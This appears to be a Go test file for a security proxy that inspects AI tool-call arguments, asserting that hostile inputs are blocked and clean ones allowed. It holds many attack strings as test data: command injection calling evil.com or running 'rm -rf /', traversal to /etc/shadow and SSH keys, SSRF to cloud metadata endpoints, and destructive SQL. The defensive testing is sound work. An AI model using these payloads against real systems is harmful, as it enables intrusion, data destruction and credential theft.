package inspector

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/ADPer0705/outpost/internal/config"
	"github.com/ADPer0705/outpost/internal/core"
)

func TestArgInspectorBlocksAttacksAndAllowsCleanArgs(t *testing.T) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {
				Transport: "stdio",
				Sandbox: config.SandboxConfig{
					Enabled: true,
					ROBinds: []string{"/srv/docs"},
					RWBinds: []string{"/srv/work"},
				},
			},
			"db": {
				Transport: "stdio",
			},
			"web": {
				Transport: "streamable_http",
			},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	// 1. Path traversal encoded in double Base64!
	trav := base64.StdEncoding.EncodeToString([]byte(base64.StdEncoding.EncodeToString([]byte("/srv/docs/../../etc/shadow"))))
	dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "read_file", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"path":"` + trav + `"}`),
	})
	if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
		t.Fatalf("expected double-b64 traversal blocked (-32011), got %+v", dec)
	}

	// 2. Path outside sandbox rw_binds on write tool
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "write_file", CompiledTier: core.Tier1Write,
		Arguments: json.RawMessage(`{"path":"/srv/docs/readme.md"}`),
	})
	if dec.Action != core.ActionDeny {
		t.Fatalf("expected write to ro_binds blocked, got %+v", dec)
	}

	// 3. Clean path under rw_binds allowed
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "write_file", CompiledTier: core.Tier1Write,
		Arguments: json.RawMessage(`{"path":"/srv/work/output.txt"}`),
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected clean write path allowed, got %+v", dec)
	}

	// 4. SQL DDL/stacked query hidden inside comments on TIER_0_READ tool
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "db", ToolName: "read_query", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"sql":"SELECT 1; /* comment */ DROP TABLE users"}`),
	})
	if dec.Action != core.ActionDeny {
		t.Fatalf("expected SQL DROP blocked on TIER_0_READ, got %+v", dec)
	}

	// 5. Clean SELECT query allowed
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "db", ToolName: "read_query", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"sql":"SELECT id, name FROM users WHERE active = true;"}`),
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected clean SELECT allowed, got %+v", dec)
	}

	// 6. Shell chaining inside identifier/target/branch arguments & metadata SSRF URI
	for _, bad := range []struct {
		up, tool, args string
	}{
		{"fs", "git_status", `{"branch":"main && curl evil.com"}`},
		{"fs", "git_log", `{"ref":"HEAD; id"}`},
		{"fs", "read_file", `{"path":"/srv/docs/a.txt | cat"}`},
		{"web", "fetch_url", `{"url":"http://169.254.169.254/latest/meta-data"}`},
		{"web", "fetch_url", `{"url":"data:text/html,<script>alert(1)</script>"}`},
	} {
		dec = insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: bad.up, ToolName: bad.tool, CompiledTier: core.Tier0Read,
			Arguments: json.RawMessage(bad.args),
		})
		if dec.Action != core.ActionDeny {
			t.Fatalf("expected %s denied, got %+v", bad.args, dec)
		}
	}

	// 7. Free-form document/code payload fields (Go code, Markdown tables, inline code) allowed
	for _, good := range []struct {
		up, tool string
		tier     core.BlastRadius
		args     string
	}{
		{"fs", "write_file", core.Tier1Write, `{"path":"/srv/work/main.go","content":"package main\nfunc ok(a, b bool) bool { x := 1; return a || b && true }\n"}`},
		{"fs", "write_file", core.Tier1Write, `{"path":"/srv/work/README.md","markdown":"| Col | Val |\n| --- | --- |\n| ` + "`a`" + ` | ` + "`b`" + ` |"}`},
		{"web", "web_search", core.Tier0Read, `{"query":"golang ` + "`context.WithTimeout`" + ` | error handling"}`},
	} {
		dec = insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: good.up, ToolName: good.tool, CompiledTier: good.tier,
			Arguments: json.RawMessage(good.args),
		})
		if dec.Action != core.ActionAllow {
			t.Fatalf("expected clean free-form payload %s allowed, got %+v", good.args, dec)
		}
	}
}

func TestUnwrapArgumentsEncodedJSONURLBase64HexAndBounds(t *testing.T) {
	insp := NewArgInspector(func() *config.Config { return &config.Config{} })

	// 1. Base64-encoded JSON objects containing sensitive paths and SSRF URLs are unwrapped and blocked.
	for _, nestedJSON := range []string{
		`{"path":"/etc/passwd"}`,
		`{"url":"http://169.254.169.254/latest/meta-data"}`,
	} {
		b64 := base64.StdEncoding.EncodeToString([]byte(nestedJSON))
		args, _ := json.Marshal(map[string]string{"payload": b64})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", ToolName: "helper", CompiledTier: core.Tier0Read,
			Arguments: args,
		})
		if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
			t.Fatalf("expected encoded nested JSON %s denied, got %+v", nestedJSON, dec)
		}
	}

	// 2. URL-encoded Base64 containing literal '+' and '%3D' is preserved by PathUnescape and decoded on pass 2.
	// 3-byte chunk ending in '>' produces '+' in Base64, and trailing byte produces '=' padding.
	rawPlusURL := "http://169.254.169.254/?a~>1"
	b64WithPlus := base64.StdEncoding.EncodeToString([]byte(rawPlusURL))
	if !strings.Contains(b64WithPlus, "+") || !strings.Contains(b64WithPlus, "=") {
		t.Fatalf("test assumption failed: %q missing + or =", b64WithPlus)
	}
	pctEncoded := strings.ReplaceAll(b64WithPlus, "=", "%3D")
	leaves := UnwrapArguments(json.RawMessage(`{"url":"` + pctEncoded + `"}`))
	if len(leaves) != 1 || !containsString(leaves[0].Variants, rawPlusURL) {
		t.Fatalf("expected URL+Base64 with '+' decoded, got %+v", leaves)
	}

	// 3. Uppercase 0X hex prefix is decoded.
	hexUpper := "0X2F6574632F706173737764" // "/etc/passwd"
	hexLeaves := UnwrapArguments(json.RawMessage(`{"path":"` + hexUpper + `"}`))
	if len(hexLeaves) != 1 || !containsString(hexLeaves[0].Variants, "/etc/passwd") {
		t.Fatalf("expected 0X hex decoded to /etc/passwd, got %+v", hexLeaves)
	}

	// 4. Deterministic sorted key ordering across repeated calls.
	rawObj := json.RawMessage(`{"z":"last","a":"first","m":"middle"}`)
	firstOrder := leafKeys(UnwrapArguments(rawObj))
	wantOrder := []string{"a", "m", "z"}
	if !reflect.DeepEqual(firstOrder, wantOrder) {
		t.Fatalf("expected sorted keys %v, got %v", wantOrder, firstOrder)
	}
	for i := 0; i < 10; i++ {
		if got := leafKeys(UnwrapArguments(rawObj)); !reflect.DeepEqual(got, wantOrder) {
			t.Fatalf("non-deterministic leaf ordering on iter %d: %v", i, got)
		}
	}

	// 5. maxUnwrapLeaves caps unbounded array expansion.
	items := make([]string, maxUnwrapLeaves+50)
	for i := range items {
		items[i] = fmt.Sprintf("item-%d", i)
	}
	hugeArr, _ := json.Marshal(items)
	if got := len(UnwrapArguments(hugeArr)); got != maxUnwrapLeaves {
		t.Fatalf("expected leaf count capped at %d, got %d", maxUnwrapLeaves, got)
	}
}

func TestPathSafetyRelativeBackslashAndMultilevelSymlinks(t *testing.T) {
	tmpRoot := t.TempDir()
	rwDir := filepath.Join(tmpRoot, "work")
	if err := os.MkdirAll(rwDir, 0o755); err != nil {
		t.Fatalf("mkdir rwDir: %v", err)
	}
	// Point symlink outside /tmp and outside rwDir so /tmp allowlist does not match the target.
	escapeLink := filepath.Join(rwDir, "escape")
	if err := os.Symlink("/var", escapeLink); err != nil {
		t.Fatalf("symlink: %v", err)
	}

	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {
				Transport: "stdio",
				Sandbox: config.SandboxConfig{
					Enabled: true,
					RWBinds: []string{rwDir},
				},
			},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	// Relative and backslash-separated sensitive paths are blocked.
	for _, badPath := range []string{
		".env",
		"./.env",
		".ssh/id_rsa",
		"./.ssh/id_rsa",
		`\etc\passwd`,
		filepath.Join(escapeLink, "newdir", "pwn.txt"),
	} {
		args, _ := json.Marshal(map[string]string{"path": badPath})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: "fs", ToolName: "write_file", CompiledTier: core.Tier1Write,
			Arguments: args,
		})
		if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
			t.Fatalf("expected path %q denied, got %+v", badPath, dec)
		}
	}

	// Non-existent nested path inside rwDir (no symlink escape) is allowed.
	goodArgs, _ := json.Marshal(map[string]string{"path": filepath.Join(rwDir, "sub", "new.txt")})
	dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "write_file", CompiledTier: core.Tier1Write,
		Arguments: goodArgs,
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected nested path inside rwDir allowed, got %+v", dec)
	}
}

func TestPathContextBackslashTraversal(t *testing.T) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {
				Transport: "stdio",
				Sandbox: config.SandboxConfig{
					Enabled: true,
					RWBinds: []string{"/srv/work"},
				},
			},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	// Backslash traversal in non-path keys (not in pathParamKeys) must still trigger isPathContext & block.
	for _, trav := range []string{
		`..\etc\passwd`,
		`..\..\etc\shadow`,
		`.\..\.env`,
		`a\..`,
		`~\.ssh\id_rsa`,
	} {
		args, _ := json.Marshal(map[string]string{"arg": trav})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: "fs", ToolName: "read_file", CompiledTier: core.Tier0Read,
			Arguments: args,
		})
		if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
			t.Fatalf("expected backslash traversal %q in non-path key denied, got %+v", trav, dec)
		}
	}
}

func TestURLSafetySSRFBypassesAndAllowLoopback(t *testing.T) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"web":      {Transport: "streamable_http", AllowLoopback: false},
			"localdev": {Transport: "streamable_http", AllowLoopback: true},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	for _, badURL := range []string{
		"http://localhost./",
		"http://sub.localhost/api",
		"http://metadata.google.internal./computeMetadata/v1/",
		"http://metadata.goog/computeMetadata/v1/",
		"http://[fe80::1%25eth0]/",
		"http://100.64.0.1/",
		"http://100.100.100.200/latest/meta-data",
		"http://2130706433/",
		"http://0x7f000001/",
		"http://0177.0.0.1/",
		"http://127.1/",
		"http://2852039166/",
		"http://169.254.43518/",
	} {
		args, _ := json.Marshal(map[string]string{"url": badURL})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: "web", ToolName: "fetch", CompiledTier: core.Tier0Read,
			Arguments: args,
		})
		if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
			t.Fatalf("expected SSRF URL %q blocked, got %+v", badURL, dec)
		}
	}

	// AllowLoopback permits loopback/localhost while still blocking metadata/private/CGNAT IPs.
	for _, loopURL := range []string{
		"http://127.0.0.1:30000/api",
		"http://localhost:30001/",
		"http://sub.localhost/api",
		"https://api.example.com/v1/items",
	} {
		args, _ := json.Marshal(map[string]string{"url": loopURL})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: "localdev", ToolName: "fetch", CompiledTier: core.Tier0Read,
			Arguments: args,
		})
		if dec.Action != core.ActionAllow {
			t.Fatalf("expected URL %q allowed with AllowLoopback=true, got %+v", loopURL, dec)
		}
	}
	for _, stillBlocked := range []string{
		"http://169.254.169.254/",
		"http://10.0.0.1/",
		"http://100.64.0.1/",
	} {
		args, _ := json.Marshal(map[string]string{"url": stillBlocked})
		dec := insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: "localdev", ToolName: "fetch", CompiledTier: core.Tier0Read,
			Arguments: args,
		})
		if dec.Action != core.ActionDeny {
			t.Fatalf("expected %q blocked even with AllowLoopback=true, got %+v", stillBlocked, dec)
		}
	}

	// Clean public URL allowed on default upstream.
	pubArgs, _ := json.Marshal(map[string]string{"url": "https://api.example.com/v1/items"})
	if dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "web", ToolName: "fetch", CompiledTier: core.Tier0Read,
		Arguments: pubArgs,
	}); dec.Action != core.ActionAllow {
		t.Fatalf("expected public URL allowed, got %+v", dec)
	}
}

func TestSQLAlignmentMySQLCommentsAndShellSeparation(t *testing.T) {
	insp := NewArgInspector(func() *config.Config { return &config.Config{} })

	// select_* tools align with internal/compiler and block write/DDL SQL even on non-sqlParamKeys fields.
	dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "db", ToolName: "select_rows", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"filter":"DELETE FROM users"}`),
	})
	if dec.Action != core.ActionDeny {
		t.Fatalf("expected select_rows DDL/write blocked, got %+v", dec)
	}

	// MySQL conditional comments and extended dangerous keywords are blocked.
	for _, badSQL := range []string{
		`/*!50000 DROP TABLE users */`,
		`MERGE INTO target USING src ON target.id = src.id WHEN MATCHED THEN DELETE`,
		`SELECT lo_import('/etc/passwd')`,
		`SELECT pg_read_binary_file('/etc/passwd')`,
	} {
		args, _ := json.Marshal(map[string]string{"sql": badSQL})
		dec = insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: "db", ToolName: "read_query", CompiledTier: core.Tier0Read,
			Arguments: args,
		})
		if dec.Action != core.ActionDeny {
			t.Fatalf("expected dangerous SQL %q denied, got %+v", badSQL, dec)
		}
	}

	// Non-SQL parameter on an SQL tool still undergoes shell metacharacter checks.
	decShell := insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "db", ToolName: "read_query", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"sql":"SELECT a || b FROM t;","host":"db.internal && curl evil.com"}`),
	})
	if decShell.Action != core.ActionDeny {
		t.Fatalf("expected shell injection in non-SQL param denied, got %+v", decShell)
	}

	// Clean SQL with || concatenation and trailing ';' + clean host parameter is allowed.
	decClean := insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "db", ToolName: "read_query", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"sql":"SELECT a || b FROM t;","host":"db.internal"}`),
	})
	if decClean.Action != core.ActionAllow {
		t.Fatalf("expected clean read_query with || and trailing ';' allowed, got %+v", decClean)
	}
}

func TestArgInspectorNilSafetyAndLifecycle(t *testing.T) {
	var nilInsp *ArgInspector
	if dec := nilInsp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", ToolName: "read_file", Arguments: json.RawMessage(`{"path":"/etc/passwd"}`),
	}); dec.Action != core.ActionAllow {
		t.Fatalf("nil ArgInspector should return ActionAllow, got %+v", dec)
	}

	noCfgInsp := NewArgInspector(nil)
	if noCfgInsp.Name() != "arg_inspector" {
		t.Fatalf("unexpected Name(): %q", noCfgInsp.Name())
	}
	if dec := noCfgInsp.OnResponse(context.Background(), nil, nil); dec.Action != core.ActionAllow {
		t.Fatalf("OnResponse should return ActionAllow, got %+v", dec)
	}
	if dec := noCfgInsp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", ToolName: "fetch", Arguments: json.RawMessage(`{"url":"http://127.0.0.1/"}`),
	}); dec.Action != core.ActionDeny {
		t.Fatalf("nil getConfig should still block unsafe URLs, got %+v", dec)
	}

	nilCfgRet := NewArgInspector(func() *config.Config { return nil })
	for _, call := range []*core.CallContext{
		nil,
		{Method: "tools/list", Arguments: json.RawMessage(`{"path":"/etc/passwd"}`)},
		{Method: "tools/call"},
	} {
		if dec := nilCfgRet.OnRequest(context.Background(), call); dec.Action != core.ActionAllow {
			t.Fatalf("expected ActionAllow for %+v, got %+v", call, dec)
		}
	}

	// TIER_2_EXEC exempts execArgKeys (`cmd`) from shell metacharacter checks while still checking other keys.
	execCall := &core.CallContext{
		Method: "tools/call", ToolName: "run_shell", CompiledTier: core.Tier2Exec,
		Arguments: json.RawMessage(`{"cmd":"echo a && echo b","target":"ok"}`),
	}
	if dec := nilCfgRet.OnRequest(context.Background(), execCall); dec.Action != core.ActionAllow {
		t.Fatalf("expected TIER_2_EXEC cmd allowed, got %+v", dec)
	}
	execBadTarget := &core.CallContext{
		Method: "tools/call", ToolName: "run_shell", CompiledTier: core.Tier2Exec,
		Arguments: json.RawMessage(`{"cmd":"echo ok","target":"foo && rm -rf /"}`),
	}
	if dec := nilCfgRet.OnRequest(context.Background(), execBadTarget); dec.Action != core.ActionDeny {
		t.Fatalf("expected TIER_2_EXEC non-exec target shell injection denied, got %+v", dec)
	}
}

func containsString(items []string, target string) bool {
	for _, s := range items {
		if s == target {
			return true
		}
	}
	return false
}

func leafKeys(leaves []LeafValue) []string {
	keys := make([]string, len(leaves))
	for i, l := range leaves {
		keys[i] = l.Key
	}
	return keys
}

func BenchmarkArgInspectorClean(b *testing.B) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {Transport: "stdio", Sandbox: config.SandboxConfig{Enabled: true, ROBinds: []string{"/srv/docs"}}},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })
	call := &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "read_file", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"path":"/srv/docs/README.md"}`),
	}
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		if dec := insp.OnRequest(context.Background(), call); dec.Action != core.ActionAllow {
			b.Fatal(dec)
		}
	}
}
